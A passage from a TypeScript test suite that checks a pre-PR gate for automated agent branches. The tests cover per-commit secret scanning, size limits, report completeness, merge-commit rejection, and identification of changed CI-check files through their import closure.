      await ok(() => { const r = gate(input({ deps: deps({ scanSecrets: (t) => (t.includes("the change") ? ["a wc_ token"] : []) }) })); return !r.pass && r.checks.some((c) => c.name.startsWith("no secret") && !c.pass); }, "a secret in the diff fails");
      await ok(() => { const r = gate(input({ workerReport: "a wc_ token leaked here", deps: deps({ scanSecrets: (t) => (t.includes("wc_") ? ["a wc_ token"] : []) }) })); return !r.pass && r.checks.find((c) => c.name.startsWith("no secret") && !c.pass)?.detail.includes("report"); }, "a secret in the worker's report fails, named as the report's");
      // A secret added in one commit and removed in the next: gone from the net diff, but in the pushed history. The scan
      // is per-commit, so it is still caught (this fails if the scan reverts to the net diff).
      const w15 = join(fixture, "work15");
      git(["clone", "-q", bare, w15], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-addremove"], w15);
      writeFileSync(join(w15, "leak.txt"), "SEEKRIT-VALUE-abc\n");
      git(["add", "leak.txt"], w15);
      git(["commit", "-q", "-m", "[core] wip add (SMD-9)"], w15);
      git(["rm", "-q", "leak.txt"], w15);
      git(["commit", "-q", "-m", "[core] cleanup (SMD-9)"], w15);
      git(["push", "-q", "origin", "agent/smd-9-addremove"], w15);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-addremove", deps: deps({ scanSecrets: (t) => (t.includes("SEEKRIT-VALUE-abc") ? ["a planted token"] : []) }) })); return !r.pass && r.checks.some((c) => c.name.startsWith("no secret") && !c.pass); }, "a secret added then removed on the branch is still caught");
      await ok(() => { const r = gate(input({ sizeCapBytes: 10 })); return !r.pass && r.checks.some((c) => c.name === "diff under the size cap" && !c.pass); }, "a diff over the size cap fails");
      await ok(() => { const r = gate(input({ workerReport: "" })); return !r.pass && r.checks.some((c) => c.name === "the worker left a report" && !c.pass); }, "an empty report fails");
      await ok(() => { const r = gate(input({ ticket: { identifier: "SMD-9", verify: ["something the report never mentions at all anywhere"] } })); return !r.pass && r.checks.some((c) => c.name === "the report addresses each Verify item" && !c.pass); }, "a Verify item the report never addresses fails");
      // Every Verify item is looked for, wherever it stands in the list (SMD-4091 PR 3 review passes 1 to 4: a check
      // that read the first item alone, the first three, the last alone, or skipped one place passed the rows before).
      const unaddressed = (verify: string[]) => checkWork(input({ workerReport: "the first thing changed again, twice, thrice, and once more", ticket: { identifier: "SMD-9", verify } })).find((x) => x.name === "the report addresses each Verify item");
      const answeredItems = ["the first thing changed", "the first thing changed again", "the first thing changed twice", "the first thing changed thrice", "the first thing changed once more"];
      await ok(() => unaddressed(answeredItems)?.pass === true && [0, 1, 2, 3, 4, 5].every((at) => { const c = unaddressed([...answeredItems.slice(0, at), "another matter entirely unaddressed", ...answeredItems.slice(at)]); return c?.pass === false && c.detail.startsWith("1 unaddressed: another matter"); }), "every Verify item is looked for: of six, the one left unanswered fails the check and is named at each of the six places; five all answered pass");
      await ok(() => { const r = gate(input({ reviewFindings: [{ summary: "", fixed: false }] })); return !r.pass && r.checks.some((c) => c.name === "every review finding is fixed or listed" && !c.pass); }, "an open finding with no text to list fails");
      await ok(() => checkWork(input({ reviewFindings: [{ summary: "x", fixed: false }, { summary: "y", fixed: true }] })).every((c) => c.pass), "an open finding WITH text, and a fixed one, pass the work check");
      // A CI-check file touched: named for the PR body.
      const w8 = join(fixture, "work8");
      git(["clone", "-q", bare, w8], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-ci"], w8);
      mkdirSync(join(w8, "scripts"), { recursive: true });
      writeFileSync(join(w8, "scripts", "check-example.ts"), "export const x = 1;\n");
      git(["add", "scripts/check-example.ts"], w8);
      git(["commit", "-q", "-m", "[core] a checker (SMD-9)"], w8);
      git(["push", "-q", "origin", "agent/smd-9-ci"], w8);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-ci" })); return r.ciCheckFiles.includes("scripts/check-example.ts"); }, "a changed CI-check file is named for the PR body");
      // The files the base's checks load (SMD-5063), read from the base's own blobs: a base that holds two checks,
      // commitlint's config, the two files no import gives, and what those import, in each form the reader follows and
      // each it does not.
      const wb = join(fixture, "work-ci-base");
      git(["clone", "-q", bare, wb], fixture);
      git(["switch", "-q", "-c", "ci-base"], wb);
      const baseFiles: Record<string, string> = {
        "scripts/check-consistency.ts": 'import { fragmentProblems } from "./fragments.ts";\nimport type { T } from "./types-only.ts";\nconst probe = \'import "./in-a-string.ts";\';\n// import "./in-a-comment.ts";\nconst cfg = await import("../db/config.mjs");\nconst built = await import(String(probe));\nconst called = require("./required.cjs");\nexport const x = [fragmentProblems, cfg, built, called] as unknown as T;\n',
        "scripts/check-landing.ts": 'import { FRAGMENT_NAME } from "./changes-index.ts";\nimport { n } from "./no-ending";\nimport { out } from "../../out-of-the-root.ts";\nimport rules from "./rules.json";\nexport const x = [FRAGMENT_NAME, n, out, rules];\n',
        "scripts/commitlint.config.ts": 'import { readTag } from "./commit-grammar.ts";\nexport default { rules: { tag: readTag } };\n',
        "scripts/fragments.ts": 'import { deep } from "./lib/deep.ts";\nexport const fragmentProblems = deep;\n',
        "scripts/lib/deep.ts": 'import { fragmentProblems } from "../fragments.ts";\nexport const deep = () => fragmentProblems;\n',
        "scripts/mechanism-yield.ts": 'import { readTag } from "./commit-grammar.ts";\nimport { helper } from "./yield-helper.ts";\nexport const y = [readTag, helper];\n',
        "scripts/rules.json": '{ "import": "./in-a-json.ts" }\n',
      };
      const PLAIN = ["scripts/types-only.ts", "scripts/in-a-string.ts", "scripts/in-a-comment.ts", "scripts/in-a-json.ts", "scripts/required.cjs", "scripts/no-ending.ts", "scripts/changes-index.ts", "scripts/commit-grammar.ts", "scripts/yield-helper.ts", "db/config.mjs", "db/config.d.mts", ...CI_CHECK_EXTRA.filter((e) => e !== "scripts/commitlint.config.ts")];
      for (const f of PLAIN) baseFiles[f] = "export const x = 1;\n";
      for (const [f, text] of Object.entries(baseFiles)) {
        mkdirSync(join(wb, f, ".."), { recursive: true });
        writeFileSync(join(wb, f), text);
      }
      git(["add", "--", ...Object.keys(baseFiles)], wb);
      git(["commit", "-q", "-m", "[core] a base with checks (SMD-1)"], wb);
      const ciBase = git(["rev-parse", "HEAD"], wb).stdout.trim();
      git(["push", "-q", "origin", "ci-base"], wb);
      // A bot branch from that base: each file of `changed` written anew, each of `deleted` removed.
      const ciBranch = (name: string, changed: string[], deleted: string[] = [], over: Partial<GateInput> = {}): GateResult => {
        const w = join(fixture, `work-${name}`);
        git(["clone", "-q", "--branch", "ci-base", bare, w], fixture);
        git(["switch", "-q", "-c", `agent/smd-9-${name}`], w);
        for (const f of changed) {
          mkdirSync(join(w, f, ".."), { recursive: true });
          writeFileSync(join(w, f), "export const x = 2;\n");
        }
        if (changed.length) git(["add", "--", ...changed], w);
        if (deleted.length) git(["rm", "-q", "--", ...deleted], w);
        git(["commit", "-q", "-m", `[core] ${name} (SMD-9)`], w);
        git(["push", "-q", "origin", `agent/smd-9-${name}`], w);
        return gate(input({ base: ciBase, branch: `agent/smd-9-${name}`, ...over }));
      };
      const said = (r: GateResult) => { const failed = r.checks.filter((c) => !c.pass && c.name !== RECORD_CHECK); return `named ${JSON.stringify(r.ciCheckFiles)}${failed.length === 0 ? "" : `; failed ${failed.map((c) => c.name).join(", ")}`}`; };
      const loaded = ciBranch("loaded", ["scripts/fragments.ts"]);
      await ok(() => passedButRecord(loaded) && JSON.stringify(loaded.ciCheckFiles) === JSON.stringify(["scripts/fragments.ts"]), `a branch that changes only scripts/fragments.ts, which the base's checker imports, passes and has it named for the PR body (${said(loaded)})`);
      // Each of these is no file of the set: what a script that is no check imports; a file imported for a type alone,
      // named in a string, a comment or a JSON file's text, reached by a require() call or by a name without its ending;
      // a declaration file beside a loaded one; a loaded file's name or a check's with more before or after it, or in
      // another folder. One file of the set is changed with them, so a fixture that broke would not read as nothing
      // named.
      const NOT_NAMED = ["scripts/mechanism-yield.ts", "scripts/yield-helper.ts", "scripts/types-only.ts", "scripts/in-a-string.ts", "scripts/in-a-comment.ts", "scripts/in-a-json.ts", "scripts/required.cjs", "scripts/no-ending.ts", "db/config.d.mts", "scripts/fragments.tsx", "scripts/old/fragments.ts", "recipes/scripts/fragments.ts", "scripts/check-example.ts.md", "db/config.mjs.txt", "scripts/sub/check-example.ts", "recipes/x/scripts/check-example.ts", "scripts/check_x.ts"];
      const beside = ciBranch("beside", [...NOT_NAMED, "db/config.mjs"]);
      await ok(() => passedButRecord(beside) && JSON.stringify(beside.ciCheckFiles) === JSON.stringify(["db/config.mjs"]), `of ${NOT_NAMED.length + 1} files changed, the one the base's checker imports is named alone: not what a script that is no check imports, a file a check names for a type, in a string, a comment or a JSON file, by require() or with no ending, nor a near name (${said(beside)})`);
      const HELD = ["db/config.mjs", ...CI_CHECK_EXTRA.filter((e) => e !== "scripts/commitlint.config.ts"), "scripts/changes-index.ts", "scripts/check-consistency.ts", "scripts/check-landing.ts", "scripts/commit-grammar.ts", "scripts/commitlint.config.ts", "scripts/fragments.ts", "scripts/lib/deep.ts", "scripts/rules.json"];
      const each = ciBranch("each", [...HELD, "scripts/check-a-new.ts", "feature-2.txt"]);
      await ok(() => passedButRecord(each) && JSON.stringify(each.ciCheckFiles) === JSON.stringify([...HELD, "scripts/check-a-new.ts"]), `each file the base's checks import, to any depth, by an import() of a literal and of a JSON file too, each check, commitlint's config and the two files no import gives are named, those the base holds first and in name order, then a check the branch adds, though its name sorts above them; a file beside them is not (${said(each)})`);
      const gone = ciBranch("gone", ["scripts/check-a-new.ts"], ["scripts/fragments.ts"]);
      await ok(() => JSON.stringify(gone.ciCheckFiles) === JSON.stringify(["scripts/fragments.ts", "scripts/check-a-new.ts"]), `a file of the set the branch deletes is named, before a check it adds (${said(gone)})`);
      // The line is of the branch's net change over the base: a file of the set changed in one commit and put back in
      // the next is not named.
      const wBack = join(fixture, "work-back");
      git(["clone", "-q", "--branch", "ci-base", bare, wBack], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-back"], wBack);
      writeFileSync(join(wBack, "scripts/fragments.ts"), "export const x = 2;\n");
      writeFileSync(join(wBack, "note-back.txt"), "a note\n");
      git(["add", "--", "scripts/fragments.ts", "note-back.txt"], wBack);
      git(["commit", "-q", "-m", "[core] there (SMD-9)"], wBack);
      writeFileSync(join(wBack, "scripts/fragments.ts"), baseFiles["scripts/fragments.ts"]);
      git(["commit", "-q", "-a", "-m", "[core] and back (SMD-9)"], wBack);
      git(["push", "-q", "origin", "agent/smd-9-back"], wBack);
      const back = gate(input({ base: ciBase, branch: "agent/smd-9-back" }));
      await ok(() => passedButRecord(back) && back.ciCheckFiles.length === 0, `a file of the set changed in one commit and put back in the next is not named: the line is of the branch's net change (${said(back)})`);
      const landingId = git(["-C", bare, "rev-parse", `${ciBase}:scripts/check-landing.ts`], fixture).stdout.trim();
      const blind = ciBranch("blind", ["scripts/fragments.ts", "note.txt"], [], { deps: deps({ git: (args) => (args.includes("cat-file") && args.includes("blob") && args.includes(landingId) ? { code: 1, stdout: "", stderr: "gone" } : git(args, fixture)) }) });
      await ok(() => !blind.pass && blind.checks.some((c) => c.name === "each commit's changes read" && !c.pass && c.detail.includes("the base's scripts/check-landing.ts: its content couldn't be read")), "a base check whose content can't be read is a failed read, said as the base's: the gate fails, so no PR is made from a set it could not read whole");
      await ok(() => { let reads = 0; const none = ciCheckSet((args) => { reads++; return git(args, fixture); }, bare, new Map()); return none.files.size === 0 && none.unread.length === 0 && reads === 0; }, "a base with no check has an empty set, and reads no blob");
      // The reader alone, on made-up files: an entry that is not there is no file of the set; a file whose text does
      // not parse, or cannot be read, is told of and the rest still read; a file of another ending is in the set and
      // read for no import.
      const made: Record<string, string | null> = { "a/e.ts": 'import "./b.ts";\nexport * from "../c/d.mjs";\nimport "./style.css";\nimport "./torn.ts";\nimport "./locked.ts";\nimport "./missing.ts";\nimport "pkg.ts";\nimport "../../x.ts";\n', "a/b.ts": 'export const w = require.resolve("./r.ts");\n', "c/d.mjs": 'import "../a/e.ts";\nimport "./only-d.ts";\n', "c/only-d.ts": "", "a/style.css": '@import "./other.css";', "a/other.css": "", "a/torn.ts": "import { from 'x", "a/locked.ts": null, "a/r.ts": "", "a/pkg.ts": "", "x.ts": "" };
      const closure = importClosure(["a/e.ts", "a/none.ts"], (f) => f in made, (f) => made[f]);
      await ok(() => JSON.stringify([...closure.files].sort()) === JSON.stringify(["a/b.ts", "a/e.ts", "a/locked.ts", "a/r.ts", "a/style.css", "a/torn.ts", "c/d.mjs", "c/only-d.ts"]) && JSON.stringify(closure.unread.sort()) === JSON.stringify(["a/locked.ts: its content couldn't be read", "a/torn.ts: its imports couldn't be read"]), `importClosure follows an import, a re-export into an .mjs file and on from it, a require.resolve and a cycle; takes a file of another ending for no import; follows no import of a file that is not there, of a bare name a sibling has, or out of the root; drops an entry that is not there; and tells of a file it cannot read or parse (${JSON.stringify([...closure.files].sort())}; ${JSON.stringify(closure.unread)})`);
      await ok(() => CI_CHECK_FILE.test("scripts/check-consistency.ts") && CI_CHECK_FILE.test("scripts/check-a_b.2.ts") && ["scripts/check_x.ts", "scripts/check-.ts", "scripts/check-a.tsx", "scripts/check-a.ts.md", "scripts/sub/check-a.ts", "scripts/check-a/b.ts", "recipes/x/scripts/check-a.ts", "scripts/Check-a.ts", "Scripts/check-a.ts"].every((p) => !CI_CHECK_FILE.test(p)), "CI_CHECK_FILE takes a check by any name in scripts/ itself, in that case, and no folder above or below it");
      await ok(() => new Set(CI_CHECK_EXTRA).size === CI_CHECK_EXTRA.length && CI_CHECK_EXTRA.every((p) => !CI_CHECK_FILE.test(p)) && [...CI_CHECK_RUN_FROM_TEXT].every((p) => CI_CHECK_EXTRA.includes(p)), "the extra entries name no file twice, and none the pattern names already; the one run from its text is one of them");
      // Review pass 3. Each ending the reader scans is read on from; a doubled slash is one; and the scan reads a file
      // as Bun runs it under CI's environment, whatever the reader's own is.
      const ENDS = ["cts", "mts", "tsx", "js", "mjs", "cjs", "jsx"];
      const ends: Record<string, string> = { "e/in.ts": `${ENDS.map((x) => `import "./k.${x}";\n`).join("")}import ".//slashes.ts";\nif (process.env.NODE_ENV !== "production") await import("./dev.ts");\nif (process.env.BUN_ENV !== "production") await import("./dev-bun.ts");\nif (!process.browser) await import("./not-browser.ts");\n`, ...Object.fromEntries(ENDS.map((x) => [`e/k.${x}`, `import "./from-${x}.ts";\n`])), ...Object.fromEntries(ENDS.map((x) => [`e/from-${x}.ts`, ""])), "e/slashes.ts": "", "e/dev.ts": "", "e/dev-bun.ts": "", "e/not-browser.ts": "" };
      const byEnding = importClosure(["e/in.ts"], (f) => f in ends, (f) => ends[f]);
      const notFollowed = Object.keys(ends).filter((f) => !byEnding.files.has(f));
      await ok(() => byEnding.unread.length === 0 && notFollowed.length === 0, `importClosure reads on from a file of each ending it scans (${ENDS.join(", ")}), takes a doubled slash for one, and follows an import behind a test of NODE_ENV, of BUN_ENV and of process.browser that CI's run of a check reaches (${notFollowed.join(", ") || "all followed"}${byEnding.unread.length ? `; ${byEnding.unread.join("; ")}` : ""})`);
      const inProduction = Bun.spawnSync([process.execPath, "--no-env-file", "-e", `import { importClosure } from ${JSON.stringify(join(import.meta.dir, "gate.ts"))}; const f = ${JSON.stringify(ends)}; const got = importClosure(["e/in.ts"], (p) => p in f, (p) => f[p]).files; console.log(got.has("e/dev.ts") && got.has("e/dev-bun.ts"));`], { env: { ...process.env, NODE_ENV: "production", BUN_ENV: "production" }, stdout: "pipe", stderr: "pipe" });
      await ok(() => inProduction.stdout.toString().trim() === "true", `a reader whose own NODE_ENV and BUN_ENV are production still follows the imports CI's run reaches (${inProduction.stdout.toString().trim() || inProduction.stderr.toString().trim().slice(0, 160)})`);
      await ok(() => ["scripts/check-ats", "scripts/check-a.mts"].every((p) => !CI_CHECK_FILE.test(p)), "CI_CHECK_FILE wants the dot before ts, and no other ending");
      // The two extras the checker loads by no import are the files its sensitivity generator names, as it writes them.
      const gen = await import("../gen-sensitivity-patterns.ts");
      await ok(() => CI_CHECK_EXTRA.includes(gen.SENSITIVITY_READER_FILE) && CI_CHECK_RUN_FROM_TEXT.has(gen.SENSITIVITY_READER_FILE) && CI_CHECK_EXTRA.includes(gen.RECIPE_SENSITIVITY_FILE) && !CI_CHECK_RUN_FROM_TEXT.has(gen.RECIPE_SENSITIVITY_FILE) && CI_CHECK_EXTRA.includes("scripts/commitlint.config.ts"), `the extras hold the file the checker's sensitivity generator runs from its text and the one the checker loads by its path, each as the generator names it, and commitlint's config (${gen.SENSITIVITY_READER_FILE}, ${gen.RECIPE_SENSITIVITY_FILE})`);
      // A base's link on an import's path, and the script entry: each in the set by its name, its blob not read. The
      // link's text here does not parse, and the script holds what the scan of a module refuses, a doubled parameter.
      const odd: Record<string, [mode: string, text: string]> = { "scripts/check-a.ts": ["100644", 'import "./link.ts";\nimport "./plain.ts";\n'], "scripts/link.ts": ["120000", '"../lib/rules.ts'], "scripts/plain.ts": ["100755", 'import "./deeper.ts";\n'], "scripts/deeper.ts": ["100644", ""], [gen.SENSITIVITY_READER_FILE]: ["100644", "function run(a, a) {}\n"] };
      const oddReads: string[] = [];
      const oddSet = ciCheckSet((args) => { const id = args[args.length - 1]; oddReads.push(id); return { code: 0, stdout: odd[id]?.[1] ?? "", stderr: "" }; }, bare, new Map(Object.entries(odd).map(([f, [mode]]) => [f, { mode, id: f, size: 1 }])));
      await ok(() => JSON.stringify([...oddSet.files].sort()) === JSON.stringify(Object.keys(odd).sort()) && oddSet.unread.length === 0 && JSON.stringify(oddReads.sort()) === JSON.stringify(["scripts/check-a.ts", "scripts/plain.ts", "scripts/deeper.ts"].sort()), `a path the base holds as a symbolic link, and the entry the checker runs as a script, are files of the set whose blobs are not read: no link's text or script's form fails the read, and an executable file is read as any other (read ${JSON.stringify(oddReads)}; ${JSON.stringify(oddSet.unread)})`);

      // A merge commit on the branch.
      const w9 = join(fixture, "work9");
      git(["clone", "-q", bare, w9], fixture);
      git(["switch", "-q", "-c", "agent/smd-9-merge"], w9);
      writeFileSync(join(w9, "m.txt"), "m\n");
      git(["add", "m.txt"], w9);
      git(["commit", "-q", "-m", "[core] m (SMD-9)"], w9);
      git(["switch", "-q", "-c", "side", base], w9);
      writeFileSync(join(w9, "s.txt"), "s\n");
      git(["add", "s.txt"], w9);
      git(["commit", "-q", "-m", "[core] s (SMD-9)"], w9);
      git(["switch", "-q", "agent/smd-9-merge"], w9);
      git(["merge", "-q", "--no-ff", "side", "-m", "[core] merge side (SMD-9)"], w9);
      git(["push", "-q", "origin", "agent/smd-9-merge"], w9);
      await ok(() => { const r = gate(input({ branch: "agent/smd-9-merge" })); return !r.pass && r.checks.some((c) => c.name === "no merge commit" && !c.pass); }, "a merge commit fails");
    });
  } finally {
    rmSync(fixture, { recursive: true, force: true });
  }

  console.log(`${passed} passed, ${failed} failed`);
  console.log(failed ? `${failed} failed` : "all passed");
  return failed ? 1 : 0;
}

if (import.meta.main) {
  if (!process.argv.slice(2).includes("--self-check")) {
    console.error("usage: bun scripts/agent-runner/gate-check.ts --self-check");
    process.exit(2);
  }
  process.exit(await selfCheck());
}
